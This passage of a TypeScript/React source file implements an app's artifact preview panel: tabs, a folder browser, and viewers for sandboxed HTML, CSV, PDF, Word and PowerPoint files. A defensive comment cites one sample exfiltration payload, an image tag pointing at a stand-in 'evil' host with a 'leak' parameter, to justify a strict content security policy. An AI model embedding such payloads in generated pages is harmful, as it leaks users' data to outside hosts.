  // The header's maximum signal: a right-aligned, muted summary value — the collapsed
  // header still answers "what's in here?". Amber only for attention states
  // (blocked/review). Panels never shout louder than this.
  summary?: ReactNode;
  summaryAttention?: boolean;
}) {
  return (
    <section className="rail-section">
      <div className="rail-section-head">
        <button
          className="rail-section-toggle"
          data-testid={`rail-toggle-${title.toLowerCase()}`}
          onClick={onToggle}
        >
          <Icon name={open ? "chevronDown" : "chevronRight"} size={14} className="rail-chev" />
          <span>{title}</span>
          {summary != null && (
            <span className={"rail-summary" + (summaryAttention ? " attention" : "")}>{summary}</span>
          )}
        </button>
        {action}
      </div>
      {open && <div className="rail-section-body">{children}</div>}
    </section>
  );
}

// OPE-91: agent-authored HTML is untrusted active content rendered inside the PRIVILEGED
// app webview (Tauri IPC). The sandbox must therefore be airtight on two axes:
//  - no `allow-same-origin`: with srcDoc, that flag would run the page same-origin with
//    the app — scripts could reach the parent document and the IPC bridge.
//  - no network: a poisoned report exfiltrates at DISPLAY time via subresources
//    (<img src="https://evil/?leak=…">). The injected CSP allows inline style/script
//    (what report interactivity needs) and data: images; everything remote is blocked.
// Injected at position 0 so it takes effect before any content the page declares.
const ARTIFACT_CSP =
  '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; ' +
  "style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:;\">";

function sandboxHtml(html: string): string {
  return ARTIFACT_CSP + html;
}

/** "+" home tab: quick actions + artifacts list (Cursor-style), not the session rail. */
function ArtifactHomePanel({
  sessionId,
  artifacts,
  onOpenArtifact,
}: {
  sessionId: string;
  artifacts: ArtifactInfo[];
  onOpenArtifact: (a: ArtifactInfo) => void;
}) {
  const { t } = useTranslation();
  const [finalsOpen, setFinalsOpen] = useState(true);
  const finalArtifacts = artifacts.filter((a) => a.final);

  const openBrowser = () => {
    const target =
      finalArtifacts.find((a) => a.kind === "html") ||
      finalArtifacts.find((a) => a.kind === "image") ||
      finalArtifacts[0];
    if (target) void revealArtifact(sessionId, target.path, "open");
  };

  const viewFolder = () => {
    if (finalArtifacts[0]) void revealArtifact(sessionId, finalArtifacts[0].path, "reveal");
  };

  const actions: {
    id: string;
    icon: "panelOpen" | "folder" | "branch" | "code";
    label: string;
    onClick?: () => void;
    disabled?: boolean;
  }[] = [
    {
      id: "browser",
      icon: "panelOpen",
      label: t("rail.home_open_browser"),
      onClick: openBrowser,
      disabled: finalArtifacts.length === 0,
    },
    {
      id: "folder",
      icon: "folder",
      label: t("rail.home_view_folder"),
      onClick: viewFolder,
      disabled: finalArtifacts.length === 0,
    },
    {
      id: "changes",
      icon: "branch",
      label: t("rail.home_view_changes"),
      disabled: true,
    },
    {
      id: "terminal",
      icon: "code",
      label: t("rail.home_open_terminal"),
      disabled: true,
    },
  ];

  return (
    <div className="artifact-home" data-testid="artifact-home">
      <div className="artifact-home-actions" role="list">
        {actions.map((a) => (
          <button
            key={a.id}
            type="button"
            role="listitem"
            className="artifact-home-action"
            data-testid={`artifact-home-action-${a.id}`}
            disabled={a.disabled}
            title={a.disabled ? t("rail.home_unavailable") : a.label}
            onClick={() => a.onClick?.()}
          >
            <Icon name={a.icon} size={16} />
            <span>{a.label}</span>
          </button>
        ))}
      </div>

      <div className="artifact-home-section">
        <button
          type="button"
          className="artifact-home-section-head"
          data-testid="artifact-home-finals-toggle"
          aria-expanded={finalsOpen}
          onClick={() => setFinalsOpen((v) => !v)}
        >
          <Icon name={finalsOpen ? "chevronDown" : "chevronRight"} size={14} />
          <span>
            {t("rail.finals_title")}
            {finalArtifacts.length ? ` (${finalArtifacts.length})` : ""}
          </span>
        </button>
        {finalsOpen && (
          <div className="artifact-home-list" data-testid="artifact-home-finals-list">
            {finalArtifacts.length === 0 ? (
              <div className="rail-muted">{t("rail.finals_empty")}</div>
            ) : (
              finalArtifacts.map((a) => (
                <button
                  key={a.path}
                  type="button"
                  className="artifact-home-row"
                  onClick={() => onOpenArtifact(a)}
                  title={a.path}
                >
                  <span className="artifact-home-row-ico">
                    <Icon name={kindIcon(a.kind)} size={16} />
                  </span>
                  <span className="artifact-home-row-name">{a.name}</span>
                </button>
              ))
            )}
          </div>
        )}
      </div>
    </div>
  );
}

/** Directory listing with up-nav, crumbs, and in-tab folder browsing. */
function FolderBrowser({
  path,
  browseRoot,
  entries,
  onOpenEntry,
  onNavigateFolder,
}: {
  path: string;
  browseRoot?: string;
  entries: { name: string; dir: boolean; size: number }[];
  onOpenEntry?: (path: string, opts?: { dir?: boolean }) => void;
  onNavigateFolder?: (path: string) => void;
}) {
  const { t } = useTranslation();
  const parent = parentArtifactPath(path);
  const atCeiling = Boolean(browseRoot && sameArtifactPath(path, browseRoot));
  const canGoUp = Boolean(parent && !atCeiling);

  const visible = [...entries]
    .filter((e) => !e.name.startsWith("."))
    .sort((a, b) => {
      if (a.dir !== b.dir) return a.dir ? -1 : 1;
      return a.name.localeCompare(b.name, undefined, { sensitivity: "base" });
    });

  const winSep = path.includes("\\") && !path.includes("/");
  const toNative = (p: string) => (winSep ? p.replace(/\//g, "\\") : p);
  const crumbs: { label: string; path: string }[] = [];
  {
    const cur = path.replace(/\\/g, "/").replace(/\/+$/, "");
    const root = (browseRoot || "").replace(/\\/g, "/").replace(/\/+$/, "");
    if (root && cur.toLowerCase().startsWith(root.toLowerCase())) {
      const rootLabel = root.split("/").filter(Boolean).pop() || root;
      crumbs.push({ label: rootLabel, path: toNative(root) });
      const rel = cur.slice(root.length).replace(/^\//, "");
      let acc = root;
      for (const part of rel.split("/").filter(Boolean)) {
        acc = `${acc}/${part}`;
        crumbs.push({ label: part, path: toNative(acc) });
      }
    } else {
      const absUnix = path.startsWith("/");
      const parts = cur.split("/").filter(Boolean);
      let acc = "";
      for (const part of parts) {
        acc = absUnix ? `${acc}/${part}` : acc ? `${acc}/${part}` : part;
        crumbs.push({ label: part, path: toNative(acc.startsWith("/") || !absUnix ? acc : `/${acc}`) });
      }
    }
  }

  const openChild = (name: string, dir: boolean) => {
    onOpenEntry?.(joinArtifactPath(path, name), { dir });
  };

  return (
    <div className="artifact-folder" data-testid="artifact-folder">
      <div className="artifact-folder-toolbar">
        <button
          type="button"
          className="artifact-icon-btn"
          data-testid="artifact-folder-up"
          disabled={!canGoUp}
          aria-label={t("rail.folder_up")}
          data-tip={t("rail.folder_up")}
          onClick={() => parent && onNavigateFolder?.(parent)}
        >
          <Icon name="arrowLeft" size={15} />
        </button>
        <nav className="artifact-folder-crumbs" aria-label={t("rail.folder_path")}>
          {crumbs.map((c, i) => {
            const last = i === crumbs.length - 1;
            return (
              <span key={c.path + i} className="artifact-folder-crumb">
                {i > 0 && <span className="artifact-folder-crumb-sep">/</span>}
                {last ? (
                  <span className="artifact-folder-crumb-here">{c.label}</span>
                ) : (
                  <button
                    type="button"
                    className="artifact-folder-crumb-btn"
                    onClick={() => onNavigateFolder?.(c.path)}
                  >
                    {c.label}
                  </button>
                )}
              </span>
            );
          })}
        </nav>
        <span className="artifact-folder-count">
          {t("rail.folder_items", { count: visible.length })}
        </span>
      </div>
      <div className="artifact-folderlist">
        {canGoUp && (
          <button
            type="button"
            className="artifact-folder-row is-parent"
            data-testid="artifact-folder-parent"
            onClick={() => parent && onNavigateFolder?.(parent)}
          >
            <Icon name="folder" size={14} />
            <span className="artifact-folder-name">..</span>
            <span className="artifact-folder-meta">{t("rail.folder_parent")}</span>
          </button>
        )}
        {visible.map((e) => (
          <button
            key={e.name}
            type="button"
            className="artifact-folder-row"
            onClick={() => openChild(e.name, e.dir)}
            onDoubleClick={() => openChild(e.name, e.dir)}
          >
            <Icon name={e.dir ? "folder" : "file"} size={14} />
            <span className="artifact-folder-name">{e.name}</span>
            {e.dir ? (
              <span className="artifact-folder-meta">{t("rail.folder_dir")}</span>
            ) : (
              <span className="artifact-folder-meta">{formatBytes(e.size)}</span>
            )}
          </button>
        ))}
        {visible.length === 0 && (
          <div className="rail-muted">{t("rail.folder_empty")}</div>
        )}
      </div>
    </div>
  );
}

function ArtifactViewer({
  sessionId,
  tabs,
  panelActive,
  panelOpen,
  panelLabel,
  panel,
  artifact,
  content,
  onReload,
  onSelectTab,
  onOpenPanel,
  onClosePanel,
  onCloseTab,
  onOpenEntry,
  onNavigateFolder,
}: {
  sessionId: string;
  tabs: ArtifactInfo[];
  panelActive: boolean;
  panelOpen: boolean;
  panelLabel: string;
  panel: ReactNode;
  artifact: ArtifactInfo | null;
  content: ArtifactContent | null;
  onReload: () => Promise<void>;
  onSelectTab: (path: string) => void;
  onOpenPanel: () => void;
  onClosePanel: () => void;
  onCloseTab: (path: string) => void;
  onOpenEntry?: (path: string, opts?: { dir?: boolean }) => void;
  onNavigateFolder?: (path: string) => void;
}) {
  const { t } = useTranslation();
  const [reloadKey, setReloadKey] = useState(0);
  const [menuOpen, setMenuOpen] = useState(false);
  const tabsRowRef = useRef<HTMLDivElement | null>(null);
  useEffect(() => {
    const el = tabsRowRef.current;
    if (!el) return;
    const blockSelect = (e: Event) => e.preventDefault();
    el.addEventListener("selectstart", blockSelect);
    return () => el.removeEventListener("selectstart", blockSelect);
  }, []);
  const [pathBubbleOpen, setPathBubbleOpen] = useState(false);
  const menuRef = useRef<HTMLDivElement | null>(null);
  useEffect(() => {
    if (!menuOpen) return;
    const close = (e: MouseEvent) => {
      if (!menuRef.current?.contains(e.target as Node)) setMenuOpen(false);
    };
    window.addEventListener("mousedown", close);
    return () => window.removeEventListener("mousedown", close);
  }, [menuOpen]);
  const isHtml = !!artifact && content?.kind === "html" && !content.error;
  const isImage = !!artifact && content?.kind === "image" && !content.error;
  const isFolder = !!artifact && (content?.kind === "folder" || artifact.kind === "folder") && !content?.error;
  const isApp =
    content?.kind === "sheet" ||
    content?.kind === "pdf" ||
    content?.kind === "docx" ||
    content?.kind === "pptx" ||
    content?.kind === "office";
  const copyableText = typeof content?.content === "string" && !content?.error;
  const item = (
    testid: string,
    icon: Parameters<typeof Icon>[0]["name"],
    label: string,
    onClick: () => void,
  ) => (
    <button
      className="artifact-menu-item"
      data-testid={testid}
      onClick={() => {
        setMenuOpen(false);
        onClick();
      }}
    >
      <Icon name={icon} size={14} />
      <span>{label}</span>
    </button>
  );

  const saveCurrent = async () => {
    if (!artifact) return;
    const name = artifact.name || "download.bin";
    const abs = (artifact.abs_path || "").trim();
    if (isTauri() && abs && (abs.startsWith("/") || /^[A-Za-z]:[\\/]/.test(abs))) {
      await saveFileAs({ defaultName: name, sourcePath: abs });
      return;
    }
    if (content?.data_url) {
      try {
        const res = await fetch(content.data_url);
        const bytes = new Uint8Array(await res.arrayBuffer());
        if (isTauri()) await saveFileAs({ defaultName: name, data: bytes });
        else {
          const a = document.createElement("a");
          a.href = content.data_url;
          a.download = name;
          a.click();
        }
      } catch {
        /* ignore */
      }
    }
  };

  return (
    <div className="artifact-viewer">
      <div
        ref={tabsRowRef}
        className="artifact-tabs-row"
        onMouseDown={(e) => {
          // Left-button press+drag must not select tab titles.
          if (e.button !== 0) return;
          window.getSelection()?.removeAllRanges();
        }}
        onDragStart={(e) => e.preventDefault()}
      >
        <div className="artifact-tabs" data-testid="artifact-tabs" role="tablist">
          {tabs.map((tab) => {
            const active = !panelActive && tab.path === artifact?.path;
            return (
              <div
                key={tab.path}
                className={"artifact-tab" + (active ? " is-active" : "")}
                role="tab"
                aria-selected={active}
              >
                <button
                  type="button"
                  className="artifact-tab-main"
                  title={tab.path}
                  onClick={() => onSelectTab(tab.path)}
                >
                  <Icon name={kindIcon(tab.kind || kindFromPath(tab.path))} size={13} />
                  <span className="artifact-tab-name">{tab.name}</span>
                </button>
                <button
                  type="button"
                  className="artifact-tab-close"
                  aria-label={t("rail.close_tab")}
                  onClick={(e) => {
                    e.stopPropagation();
                    onCloseTab(tab.path);
                  }}
                >
                  <Icon name="x" size={11} />
                </button>
              </div>
            );
          })}
          {panelOpen && (
            <div
              className={"artifact-tab artifact-tab-panel" + (panelActive ? " is-active" : "")}
              role="tab"
              aria-selected={panelActive}
            >
              <button
                type="button"
                className="artifact-tab-main"
                data-testid="artifact-panel-tab"
                onClick={onOpenPanel}
              >
                <Icon name="file" size={13} />
                <span className="artifact-tab-name">{panelLabel}</span>
              </button>
              <button
                type="button"
                className="artifact-tab-close"
                data-testid="artifact-panel-close"
                aria-label={t("rail.close_tab")}
                onClick={(e) => {
                  e.stopPropagation();
                  onClosePanel();
                }}
              >
                <Icon name="x" size={11} />
              </button>
            </div>
          )}
        </div>
        <div className="artifact-tabs-end">
          <button
            type="button"
            className="artifact-icon-btn artifact-tab-add"
            data-testid="artifact-tab-add"
            data-tip={t("rail.open_new_tab")}
            aria-label={t("rail.open_new_tab")}
            onClick={onOpenPanel}
          >
            <Icon name="plus" size={15} />
          </button>
          <StretchButton
            className="artifact-icon-btn artifact-tabs-stretch"
            labels={{ stretch: t("rail.stretch"), unstretch: t("rail.unstretch") }}
          />
        </div>
      </div>
      {panelActive ? (
        <div className="artifact-home-panel" data-testid="artifact-home-panel">
          {panel}
        </div>
      ) : artifact ? (
        <>
          <div className="artifact-head">
            <div className="artifact-heading">
              <div className="artifact-title">
                <span className="artifact-title-name">{artifact.name}</span>
                <div
                  className={"artifact-path-wrap" + (pathBubbleOpen ? " is-open" : "")}
                  onMouseEnter={() => setPathBubbleOpen(true)}
                  onMouseLeave={() => setPathBubbleOpen(false)}
                  onFocusCapture={() => setPathBubbleOpen(true)}
                  onBlurCapture={(e) => {
                    if (!e.currentTarget.contains(e.relatedTarget as Node)) {
                      setPathBubbleOpen(false);
                    }
                  }}
                >
                  <button
                    type="button"
                    className="artifact-path-btn"
                    aria-label={t("rail.file_path")}
                    aria-expanded={pathBubbleOpen}
                    aria-describedby="artifact-path-bubble"
                    data-testid="artifact-path-tip"
                  >
                    <Icon name="file" size={16} />
                  </button>
                  <div
                    id="artifact-path-bubble"
                    className="artifact-path-bubble"
                    role="tooltip"
                    data-testid="artifact-path-bubble"
                  >
                    <button
                      type="button"
                      className="artifact-path-link"
                      title={t("rail.show_in_folder")}
                      onClick={() => {
                        setPathBubbleOpen(false);
                        void revealArtifact(sessionId, artifact.path, "reveal");
                      }}
                    >
                      {artifact.abs_path || artifact.path}
                    </button>
                  </div>
                </div>
              </div>
            </div>
            <div className="rail-actions">
              {(isHtml || isFolder) && (
                <button
                  className="artifact-icon-btn"
                  onClick={async () => {
                    await onReload();
                    setReloadKey((k) => k + 1);
                  }}
                  aria-label={t("rail.reload_preview")}
                  data-tip={t("rail.reload")}
                >
                  <Icon name="refresh" size={16} />
                </button>
              )}
              <div className="artifact-menu-wrap" ref={menuRef}>
                <button
                  className="artifact-icon-btn"
                  data-testid="artifact-more"
                  aria-label={t("rail.more_actions")}
                  data-tip={t("rail.more")}
                  onClick={() => setMenuOpen((v) => !v)}
                >
                  <Icon name="moreHorizontalCircle" size={18} />
                </button>
                {menuOpen && (
                  <div className="artifact-menu" data-testid="artifact-menu">
                    {copyableText &&
                      item("artifact-copy-contents", "copy", t("rail.copy_contents"), () =>
                        navigator.clipboard?.writeText(content?.content || ""),
                      )}
                    {item("artifact-copy-path", "file", t("rail.copy_path"), () =>
                      navigator.clipboard?.writeText(artifact.abs_path || artifact.path),
                    )}
                    <div className="artifact-menu-div" />
                    {isHtml &&
                      item("artifact-open-browser", "panelOpen", t("rail.open_in_browser"), () =>
                        revealArtifact(sessionId, artifact.path, "open"),
                      )}
                    {(isApp || isImage || isFolder) &&
                      item("artifact-open-app", "panelOpen", t("rail.open_in_default"), () =>
                        revealArtifact(sessionId, artifact.path, "open"),
                      )}
                    {item("artifact-reveal", "folder", t("rail.reveal_in_finder"), () =>
                      revealArtifact(sessionId, artifact.path, "reveal"),
                    )}
                    {!isFolder &&
                      (isImage || !!content?.data_url || !!artifact.abs_path) &&
                      item("artifact-save-as", "save", t("transcript.image_menu.save_as"), () => {
                        void saveCurrent();
                      })}
                  </div>
                )}
              </div>
            </div>
          </div>
          <div className={"artifact-preview" + (isImage ? " is-image" : "")}>
            {!content ? (
              <div className="rail-muted">{t("rail.loading")}</div>
            ) : content.error ? (
              <div className="artifact-open-prompt">
                <div className="rail-error">{localizeServerNotice(content.error)}</div>
                {/^[~/]|^[A-Za-z]:[\\/]/.test(artifact.path) && (
                  <button
                    className="btn sm"
                    data-testid="artifact-open-escaped"
                    onClick={() => revealArtifact(sessionId, artifact.path, "open")}
                  >
                    {/\.html?$/i.test(artifact.name)
                      ? t("rail.open_in_browser")
                      : t("rail.open_in_default")}
                  </button>
                )}
              </div>
            ) : content.kind === "html" ? (
              <iframe
                key={`${artifact.path}-${reloadKey}`}
                sandbox="allow-scripts"
                className="artifact-frame"
                data-testid="artifact-frame"
                srcDoc={sandboxHtml(content.content || "")}
              />
            ) : content.kind === "markdown" ? (
              <div className="artifact-md">
                <Markdown text={content.content || ""} />
              </div>
            ) : content.kind === "image" ? (
              <ImageCanvasPreview src={content.data_url || ""} absPath={artifact.abs_path} />
            ) : content.kind === "pdf" ? (
              <PdfViewer dataUrl={content.data_url || ""} />
            ) : content.kind === "docx" ||
              (isWordOpenXml(artifact.name) &&
                (content.kind === "office" || !!content.data_url || !!artifact.abs_path)) ? (
              <DocxViewer dataUrl={content.data_url || ""} absPath={artifact.abs_path} />
            ) : content.kind === "pptx" ||
              (isPptOpenXml(artifact.name) &&
                (content.kind === "office" || !!content.data_url || !!artifact.abs_path)) ? (
              <PptxViewer dataUrl={content.data_url || ""} absPath={artifact.abs_path} />
            ) : content.kind === "csv" ? (
              <CsvTable text={content.content || ""} />
            ) : content.kind === "sheet" || isSheetFile(artifact.name) ? (
              <SheetViewer dataUrl={content.data_url || ""} absPath={artifact.abs_path} />
            ) : content.kind === "folder" ? (
              <FolderBrowser
                path={artifact.path}
                browseRoot={artifact.browseRoot}
                entries={content.entries || []}
                onOpenEntry={onOpenEntry}
                onNavigateFolder={onNavigateFolder}
              />
            ) : content.kind === "office" ? (
              <div className="artifact-open-prompt">
                <Icon name="panelOpen" size={28} />
                <p>
                  {t("rail.office_no_preview", {
                    type: /\.ppt$/i.test(artifact.name)
                      ? "PowerPoint"
                      : /\.doc$/i.test(artifact.name)
                        ? "Word"
                        : "Office",
                  })}
                </p>
                <p className="rail-muted">{t("rail.office_supported_hint")}</p>
                <button className="btn sm" onClick={() => revealArtifact(sessionId, artifact.path, "open")}>
                  {t("rail.open_in_default")}
                </button>
              </div>
            ) : (
              <pre className="artifact-code">{content.content}</pre>
            )}
          </div>
        </>
      ) : null}
    </div>
  );
}


const MAX_TABLE_ROWS = 500;

function GridTable({ rows, note }: { rows: unknown[][]; note?: string }) {
  const { t } = useTranslation();
  const [head, ...body] = rows;
  return (
    <div className="artifact-tablewrap">
      <table className="artifact-table">
        {head && (
          <thead>
            <tr>{head.map((c, i) => <th key={i}>{String(c ?? "")}</th>)}</tr>
          </thead>
        )}
        <tbody>
          {body.slice(0, MAX_TABLE_ROWS).map((r, i) => (
            <tr key={i}>{r.map((c, j) => <td key={j}>{String(c ?? "")}</td>)}</tr>
          ))}
        </tbody>
      </table>
      {(note || body.length > MAX_TABLE_ROWS) && (
        <div className="rail-muted artifact-table-note">
          {note}
          {body.length > MAX_TABLE_ROWS ? ` ${t("rail.table_truncated", { max: MAX_TABLE_ROWS, total: body.length })}` : ""}
        </div>
      )}
    </div>
  );
}

// Minimal RFC-4180-ish CSV parsing: quoted fields, escaped quotes, CRLF. TSV via tab sniffing.
function parseCsv(text: string): string[][] {
  const delim = text.includes("\t") && !text.split("\n")[0]?.includes(",") ? "\t" : ",";
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = "";
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"') {
        if (text[i + 1] === '"') {
          cell += '"';
          i++;
        } else quoted = false;
      } else cell += ch;
    } else if (ch === '"') quoted = true;
    else if (ch === delim) {
      row.push(cell);
      cell = "";
    } else if (ch === "\n" || ch === "\r") {
      if (ch === "\r" && text[i + 1] === "\n") i++;
      row.push(cell);
      cell = "";
      rows.push(row);
      row = [];
    } else cell += ch;
  }
  if (cell !== "" || row.length) {
    row.push(cell);
    rows.push(row);
  }
  return rows.filter((r) => r.some((c) => c !== ""));
}

function CsvTable({ text }: { text: string }) {
  const { t } = useTranslation();
  const rows = parseCsv(text);
  if (!rows.length) return <div className="rail-muted artifact-table-note">{t("rail.empty_file")}</div>;
  return <GridTable rows={rows} />;
}

// xlsx/xls preview via SheetJS (loaded on demand — it's a heavy module): sheet tabs + a capped
// grid. Real spreadsheet work belongs in Numbers/Excel via "Open in default app".
/** Older WKWebView (e.g. macOS Monterey) has no Promise.withResolvers — pdf.js needs it. */
function ensurePromiseWithResolvers() {
  const P = Promise as typeof Promise & {
    withResolvers?: <T>() => {
      promise: Promise<T>;
      resolve: (value: T | PromiseLike<T>) => void;
      reject: (reason?: unknown) => void;
    };
  };
  if (typeof P.withResolvers === "function") return;
  P.withResolvers = function withResolvers<T>() {
    let resolve!: (value: T | PromiseLike<T>) => void;
    let reject!: (reason?: unknown) => void;
    const promise = new Promise<T>((res, rej) => {
      resolve = res;
      reject = rej;
    });
    return { promise, resolve, reject };
  };
}

/**
 * PDF preview for Tauri WKWebView.
 *
 * Market options surveyed:
 * - Native `<iframe>` / `<embed>`: gray pane in WKWebView (no PDF plugin) — unusable here.
 * - react-pdf / raw pdfjs-dist + Web Worker: mainstream on web, but Tauri often fails on
 *   `.mjs` worker MIME / module-worker handshake → "fake worker failed: Unexpected token '{'".
 * - Commercial (Apryse / PSPDFKit): overkill for rail preview.
 * - Main-thread pdf.js (GitCat / Graphium pattern): import worker module so
 *   `globalThis.pdfjsWorker` is set → pdf.js uses inline fake worker, no Worker spawn.
 */
const PDF_PREVIEW_MAX_PAGES = 40;

function PdfViewer({ dataUrl }: { dataUrl: string }) {
  const { t } = useTranslation();
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(true);
  const [truncatedNote, setTruncatedNote] = useState("");
  const holder = useRef<HTMLDivElement | null>(null);

  useEffect(() => {
    let cancelled = false;
    setError("");
    setLoading(true);
    setTruncatedNote("");
    const base64 = dataUrl.split(",")[1] || "";
    ensurePromiseWithResolvers();
    (async () => {
      // Register WorkerMessageHandler on the main thread BEFORE getDocument — skips broken Worker.
      await import("pdfjs-dist/legacy/build/pdf.worker.mjs");
      const pdfjs = await import("pdfjs-dist/legacy/build/pdf.mjs");
      const bytes = Uint8Array.from(atob(base64), (c) => c.charCodeAt(0));
      const doc = await pdfjs.getDocument({ data: bytes }).promise;
      const el = holder.current;
      if (cancelled || !el) return;
      el.innerHTML = "";
      const width = el.clientWidth || 640;
      const dpr = Math.min(window.devicePixelRatio || 1, 2);
      const total = doc.numPages;
      const pages = Math.min(total, PDF_PREVIEW_MAX_PAGES);
      if (total > pages) {
        setTruncatedNote(t("rail.pdf_truncated", { shown: pages, total }));
      }
      for (let i = 1; i <= pages; i++) {
        const page = await doc.getPage(i);
        const base = page.getViewport({ scale: 1 });
        const viewport = page.getViewport({ scale: (width / base.width) * dpr });
        const canvas = document.createElement("canvas");
        canvas.width = viewport.width;
        canvas.height = viewport.height;
        canvas.className = "artifact-pdf-page";
        await page.render({ canvasContext: canvas.getContext("2d")!, viewport }).promise;
        if (cancelled) return;
        el.appendChild(canvas);
      }
      if (!cancelled) setLoading(false);
    })().catch((e) => {
      if (!cancelled) setError(String(e?.message || e));
    });
    return () => {
      cancelled = true;
    };
  }, [dataUrl, t]);

  if (error) return <div className="rail-error artifact-table-note">{t("rail.pdf_error", { error })}</div>;
  return (
    <div className="artifact-pdfjs">
      {loading && <div className="rail-muted artifact-table-note">{t("rail.pdf_rendering")}</div>}
      <div ref={holder} />
      {truncatedNote ? <div className="rail-muted artifact-table-note">{truncatedNote}</div> : null}
    </div>
  );
}

function isWordOpenXml(name: string): boolean {
  return /\.docx$/i.test(name) || /\.docm$/i.test(name);
}

function isPptOpenXml(name: string): boolean {
  return /\.pptx$/i.test(name) || /\.pptm$/i.test(name);
}

function isSheetFile(name: string): boolean {
  return /\.(xlsx|xls|xlsm|ods)$/i.test(name);
}

async function arrayBufferFromBinarySource(dataUrl: string, absPath?: string): Promise<ArrayBuffer> {
  const base64 = dataUrl.includes(",") ? dataUrl.split(",")[1] || "" : "";
  if (base64) {
    const bytes = Uint8Array.from(atob(base64), (c) => c.charCodeAt(0));
    return bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength);
  }
  const path = (absPath || "").trim();
  if (!path) throw new Error("missing document bytes");
  const convert = (globalThis as { __TAURI__?: { core?: { convertFileSrc?: (p: string) => string } } })
    .__TAURI__?.core?.convertFileSrc;
  const url =
    typeof convert === "function"
      ? convert(path)
      : path.startsWith("/")
        ? `file://${encodeURI(path)}`
        : `file:///${encodeURI(path.replace(/\\/g, "/"))}`;
  const res = await fetch(url);
  if (!res.ok) throw new Error(`failed to load file (${res.status})`);
  return res.arrayBuffer();
}

function mediaMimeFromPath(path: string): string {
  const ext = (path.split(".").pop() || "").toLowerCase();
  if (ext === "png") return "image/png";
  if (ext === "jpg" || ext === "jpeg") return "image/jpeg";
  if (ext === "gif") return "image/gif";
  if (ext === "webp") return "image/webp";
  if (ext === "emf" || ext === "wmf") return "";
  return "image/png";
}

type PptxSlide = { label: string; lines: string[]; images: string[] };

async function parsePptxSlides(ab: ArrayBuffer): Promise<PptxSlide[]> {
  const JSZip = (await import("jszip")).default;
  const zip = await JSZip.loadAsync(ab);
  const slideNames = Object.keys(zip.files)
    .filter((n) => /^ppt\/slides\/slide\d+\.xml$/i.test(n))
    .sort((a, b) => {
      const na = Number(/slide(\d+)/i.exec(a)?.[1] || 0);
      const nb = Number(/slide(\d+)/i.exec(b)?.[1] || 0);
      return na - nb;
    });

  const slides: PptxSlide[] = [];
  for (const name of slideNames) {
    const file = zip.file(name);
    if (!file) continue;
    const xml = await file.async("string");
    const doc = new DOMParser().parseFromString(xml, "application/xml");
    const lines = Array.from(doc.getElementsByTagName("a:t"))
      .map((n) => (n.textContent || "").trim())
      .filter(Boolean);
    // Dedupe consecutive identical runs (common in PPTX text runs).
    const deduped: string[] = [];
    for (const line of lines) {
      if (deduped[deduped.length - 1] !== line) deduped.push(line);
    }

    const images: string[] = [];
    const relPath = name.replace(/^(ppt\/slides\/)(slide\d+\.xml)$/i, "$1_rels/$2.rels");
    const relFile = zip.file(relPath);
    if (relFile) {
      const relXml = await relFile.async("string");
      const relDoc = new DOMParser().parseFromString(relXml, "application/xml");
      for (const rel of Array.from(relDoc.getElementsByTagName("Relationship"))) {
        const type = rel.getAttribute("Type") || "";
        const target = (rel.getAttribute("Target") || "").replace(/\\/g, "/");
        if (!type.includes("/image") || !target) continue;
        let resolved = target;
        if (target.startsWith("/")) resolved = target.replace(/^\/+/, "");
        else if (target.startsWith("../")) resolved = `ppt/${target.replace(/^\.\.\//, "")}`;
        else resolved = `ppt/slides/${target}`;
        const media = zip.file(resolved);
        if (!media) continue;
        const mime = mediaMimeFromPath(resolved);
        if (!mime) continue;
        const b64 = await media.async("base64");
        images.push(`data:${mime};base64,${b64}`);
        if (images.length >= 8) break;
      }
    }

    const idx = slides.length + 1;
    slides.push({
      label: deduped[0] ? `${idx}. ${deduped[0].slice(0, 36)}` : `Slide ${idx}`,
      lines: deduped,
      images,
    });
  }
  return slides;
}

/** Word (.docx) preview via mammoth → HTML (layout approx.; open in Word for fidelity). */
function DocxViewer({ dataUrl, absPath }: { dataUrl: string; absPath?: string }) {
  const { t } = useTranslation();
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(true);
  const holder = useRef<HTMLDivElement | null>(null);

  useEffect(() => {
    let cancelled = false;
    setError("");
    setLoading(true);
    if (holder.current) holder.current.innerHTML = "";
    import("mammoth")
      .then(async (mammoth) => {
        const ab = await arrayBufferFromBinarySource(dataUrl, absPath);
        const result = await mammoth.convertToHtml({ arrayBuffer: ab });
        if (cancelled) return;
        const el = holder.current;
        if (!el) return;
        el.innerHTML = result.value || `<p class="rail-muted">${t("rail.docx_empty")}</p>`;
        setLoading(false);
      })
      .catch((e) => {
        if (cancelled) return;
        setLoading(false);
        setError(String(e?.message || e));
      });
    return () => {
      cancelled = true;
    };
  }, [dataUrl, absPath, t]);

  if (error) return <div className="rail-error artifact-table-note">{t("rail.docx_error", { error })}</div>;
  return (
    <div className="artifact-docx">
      {loading && <div className="rail-muted artifact-table-note">{t("rail.docx_rendering")}</div>}
      <div className="artifact-docx-body" ref={holder} />
    </div>
  );
}

/** PowerPoint (.pptx) preview: slide text + embedded images (layout approx.). */
function PptxViewer({ dataUrl, absPath }: { dataUrl: string; absPath?: string }) {
  const { t } = useTranslation();
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(true);
  const [slides, setSlides] = useState<PptxSlide[] | null>(null);
  const [active, setActive] = useState(0);

  useEffect(() => {
    let cancelled = false;
    setError("");
    setLoading(true);
    setSlides(null);
    setActive(0);
    arrayBufferFromBinarySource(dataUrl, absPath)
      .then((ab) => parsePptxSlides(ab))
      .then((parsed) => {
        if (cancelled) return;
        setSlides(parsed);
        setLoading(false);
      })
      .catch((e) => {
        if (cancelled) return;
        setLoading(false);
        setError(String(e?.message || e));
      });
    return () => {
      cancelled = true;
    };
  }, [dataUrl, absPath]);

  if (error) return <div className="rail-error artifact-table-note">{t("rail.pptx_error", { error })}</div>;
  if (loading || !slides) return <div className="rail-muted artifact-table-note">{t("rail.pptx_rendering")}</div>;
  if (!slides.length) return <div className="rail-muted artifact-table-note">{t("rail.pptx_empty")}</div>;
  const slide = slides[Math.min(active, slides.length - 1)];
  return (
    <div className="pptx-viewer">
      <div className="sheet-tabs pptx-tabs">
        {slides.map((s, i) => (
          <button
            key={`${s.label}-${i}`}
            type="button"
